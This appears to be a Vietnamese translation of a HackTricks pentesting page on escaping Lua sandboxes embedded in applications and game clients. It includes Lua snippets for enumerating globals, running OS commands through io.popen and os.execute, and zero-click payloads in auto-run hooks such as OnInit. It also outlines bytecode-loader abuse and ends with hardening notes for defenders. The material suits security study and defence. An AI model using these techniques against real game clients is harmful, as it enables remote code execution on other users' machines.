# <span class="translation-source-anchor" id="bypass-lua-sandboxes-embedded-vms-game-clients"></span>Vượt qua sandbox Lua (VM nhúng, ứng dụng trò chơi)

{{#include ../../../banners/hacktricks-training.md}}

Trang này tổng hợp các kỹ thuật thực tiễn để liệt kê và thoát khỏi các “sandbox” Lua được nhúng trong ứng dụng (đặc biệt là ứng dụng trò chơi, plugin hoặc bộ máy chạy tập lệnh trong ứng dụng). Nhiều bộ máy cung cấp môi trường Lua bị giới hạn, nhưng vẫn để lộ các biến toàn cục mạnh có thể truy cập, cho phép thực thi lệnh tùy ý hoặc thậm chí gây hỏng bộ nhớ gốc khi có bộ nạp bytecode.

Ý chính:
- Coi VM là một môi trường chưa biết: liệt kê _G và tìm xem có thể truy cập những nguyên hàm nguy hiểm nào.
- Khi stdout/print bị chặn, hãy tận dụng bất kỳ kênh UI/IPC nào trong VM làm nơi xuất dữ liệu để quan sát kết quả.
- Nếu io/os được cung cấp, bạn thường có thể thực thi lệnh trực tiếp (io.popen, os.execute).
- Nếu load/loadstring/loadfile được cung cấp, việc thực thi bytecode Lua được tạo riêng có thể phá vỡ an toàn bộ nhớ ở một số phiên bản (trình xác minh ≤5.1 có thể bị vượt qua; 5.2 đã loại bỏ trình xác minh), cho phép khai thác nâng cao.

## <span class="translation-source-anchor" id="enumerate-the-sandboxed-environment"></span>Liệt kê môi trường sandbox

- Xuất toàn bộ môi trường toàn cục để kiểm kê các bảng/hàm có thể truy cập:

```lua
-- Minimal _G dumper for any Lua sandbox with some output primitive `out`
local function dump_globals(out)
  out("=== DUMPING _G ===")
  for k, v in pairs(_G) do
    out(tostring(k) .. " = " .. tostring(v))
  end
end
```

- Nếu không có print(), hãy tận dụng lại các kênh trong VM. Ví dụ từ VM tập lệnh nhà ở trong một trò chơi MMO, nơi đầu ra trò chuyện chỉ hoạt động sau khi gọi âm thanh; đoạn sau tạo một hàm xuất dữ liệu đáng tin cậy:<sup>[[1]](#references)</sup>

```lua
-- Build an output channel using in-game primitives
local function ButlerOut(label)
  -- Some engines require enabling an audio channel before speaking
  H.PlaySound(0, "r[1]") -- quirk: required before H.Say()
  return function(msg)
    H.Say(label or 1, msg)
  end
end

function OnMenu(menuNum)
  if menuNum ~= 3 then return end
  local out = ButlerOut(1)
  dump_globals(out)
end
```

Khái quát hóa mẫu này cho mục tiêu của bạn: bất kỳ hộp văn bản, thông báo bật lên, trình ghi nhật ký hoặc lệnh gọi lại UI nào nhận chuỗi đều có thể đóng vai trò stdout để trinh sát.

## <span class="translation-source-anchor" id="direct-command-execution-if-ioos-is-exposed"></span>Thực thi lệnh trực tiếp nếu io/os được cung cấp

Nếu sandbox vẫn cung cấp các thư viện chuẩn io hoặc os, nhiều khả năng bạn có thể thực thi lệnh ngay lập tức:

```lua
-- Windows example
io.popen("calc.exe")

-- Cross-platform variants depending on exposure
os.execute("/usr/bin/id")
io.popen("/bin/sh -c 'id'")
```

Notes:

- Việc thực thi diễn ra bên trong tiến trình ứng dụng; nhiều lớp chống gian lận/chống gỡ lỗi chặn trình gỡ lỗi bên ngoài sẽ không ngăn được việc tạo tiến trình bên trong VM.
- Ngoài ra, hãy kiểm tra: package.loadlib (tải DLL/.so tùy ý), require cùng các mô-đun gốc, ffi của LuaJIT (nếu có) và thư viện debug (có thể nâng quyền bên trong VM).

## <span class="translation-source-anchor" id="zero-click-triggers-via-auto-run-callbacks"></span>Kích hoạt không cần tương tác qua các lệnh gọi lại tự chạy

Nếu ứng dụng chủ đẩy tập lệnh đến các máy khách và VM cung cấp các hook tự chạy (ví dụ: OnInit/OnLoad/OnEnter), hãy đặt payload của bạn vào đó để xâm nhập qua lượt truy cập ngay khi tập lệnh được tải:<sup>[[1]](#references)</sup>

```lua
function OnInit()
  io.popen("calc.exe") -- or any command
end
```

Bất kỳ lệnh gọi lại tương đương nào (OnLoad, OnEnter, v.v.) cũng có thể khái quát hóa kỹ thuật này khi tập lệnh được truyền và tự động thực thi trên máy khách.

## <span class="translation-source-anchor" id="dangerous-primitives-to-hunt-during-recon"></span>Các nguyên hàm nguy hiểm cần tìm trong quá trình trinh sát

Trong khi liệt kê _G, hãy đặc biệt tìm:
- io, os: io.popen, os.execute, I/O tệp, truy cập môi trường.
- load, loadstring, loadfile, dofile: thực thi mã nguồn hoặc bytecode; hỗ trợ tải bytecode không đáng tin cậy.
- package, package.loadlib, require: tải thư viện động và bề mặt mô-đun.
- gỡ lỗi: setfenv/getfenv (≤5.1), getupvalue/setupvalue, getinfo và các hook.
- Chỉ LuaJIT: ffi.cdef, ffi.load để gọi trực tiếp mã native.

Ví dụ sử dụng tối giản (nếu truy cập được):

API loader của Lua đã thay đổi qua các phiên bản: trong Lua 5.1, `load` đọc từ một hàm reader còn `loadstring` đọc từ một chuỗi; `load` của Lua 5.2 chấp nhận chuỗi hoặc hàm reader, còn `loadstring` không còn được khuyến nghị vì có hàm tương đương.<sup>[[5]](#references)[[6]](#references)</sup>

```lua
-- Lua 5.2+ source loader; Lua 5.1 use loadstring("return 1+1")
local f = load("return 1+1")
print(f()) -- 2

-- Lua 5.1 string/bytecode loader
local bc = string.dump(function() return 0x1337 end)
local g = loadstring(bc) -- in 5.1 may run precompiled bytecode
print(g())

-- Load native library symbol (if allowed)
local mylib = package.loadlib("./libfoo.so", "luaopen_foo")
local foo = mylib()
```

## <span class="translation-source-anchor" id="optional-escalation-abusing-lua-bytecode-loaders"></span>Leo thang tùy chọn: lạm dụng loader bytecode Lua

Khi có thể truy cập load/loadstring/loadfile nhưng io/os bị hạn chế, việc thực thi bytecode Lua được tạo thủ công có thể dẫn đến các khả năng làm lộ và làm hỏng bộ nhớ. Các điểm chính:
- Lua ≤ 5.1 có bộ xác minh bytecode, nhưng đã biết các cách vượt qua bộ xác minh này.<sup>[[4]](#references)</sup>
- Lua 5.2 loại bỏ hoàn toàn bộ xác minh (lập trường chính thức: ứng dụng nên từ chối các chunk biên dịch sẵn), khiến bề mặt tấn công rộng hơn nếu không cấm tải bytecode.<sup>[[2]](#references)[[3]](#references)</sup>
- Quy trình thường gồm: làm lộ con trỏ qua đầu ra trong VM, tạo bytecode để gây nhầm lẫn kiểu (ví dụ quanh FORLOOP hoặc các opcode khác), rồi chuyển sang đọc/ghi tùy ý hoặc thực thi mã native.<sup>[[2]](#references)[[4]](#references)</sup>

Hướng này phụ thuộc vào engine/phiên bản và cần RE. Xem tài liệu tham khảo để tìm hiểu sâu, các kỹ thuật khai thác và ví dụ về gadget trong trò chơi.

## <span class="translation-source-anchor" id="detection-and-hardening-notes-for-defenders"></span>Ghi chú về phát hiện và gia cố bảo mật (dành cho người phòng thủ)

- Phía máy chủ: từ chối hoặc viết lại script của người dùng; chỉ cho phép API an toàn theo danh sách cho phép; loại bỏ hoặc vô hiệu hóa io, os, load/loadstring/loadfile/dofile, package.loadlib, debug, ffi.
- Phía máy khách: chạy Lua với _ENV tối thiểu, cấm tải bytecode, khôi phục bộ xác minh bytecode nghiêm ngặt hoặc kiểm tra chữ ký, và chặn việc tạo tiến trình từ tiến trình máy khách.
- Dữ liệu đo từ xa: cảnh báo khi gameclient tạo tiến trình con ngay sau khi tải script; đối chiếu với các sự kiện UI/chat/script.

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Ngôi nhà này bị ma ám: lỗ hổng RCE tồn tại suốt một thập kỷ trong máy khách AION (VM Lua dùng cho nhà ở)](https://appsec.space/posts/aion-housing-exploit/)
- [2] [Phân tích bytecode: khám phá các lỗ hổng bảo mật Lua của Factorio](https://memorycorruption.net/posts/rce-lua-factorio/)
- [3] [lua-l (2009): Thảo luận về việc loại bỏ bộ xác minh bytecode](https://web.archive.org/web/20230308193701/https://lua-users.org/lists/lua-l/2009-03/msg00039.html)
- [4] [Khai thác bytecode Lua 5.1 (gist ghi lại các cách vượt bộ xác minh và ghi chú)](https://gist.github.com/ulidtko/51b8671260db79da64d193e41d7e7d16)
- [5] [Sổ tay tham khảo Lua 5.1](https://www.lua.org/manual/5.1/manual.html#pdf-loadstring)
- [6] [Sổ tay tham khảo Lua 5.2](https://www.lua.org/manual/5.2/manual.html#pdf-load)

{{#include ../../../banners/hacktricks-training.md}}
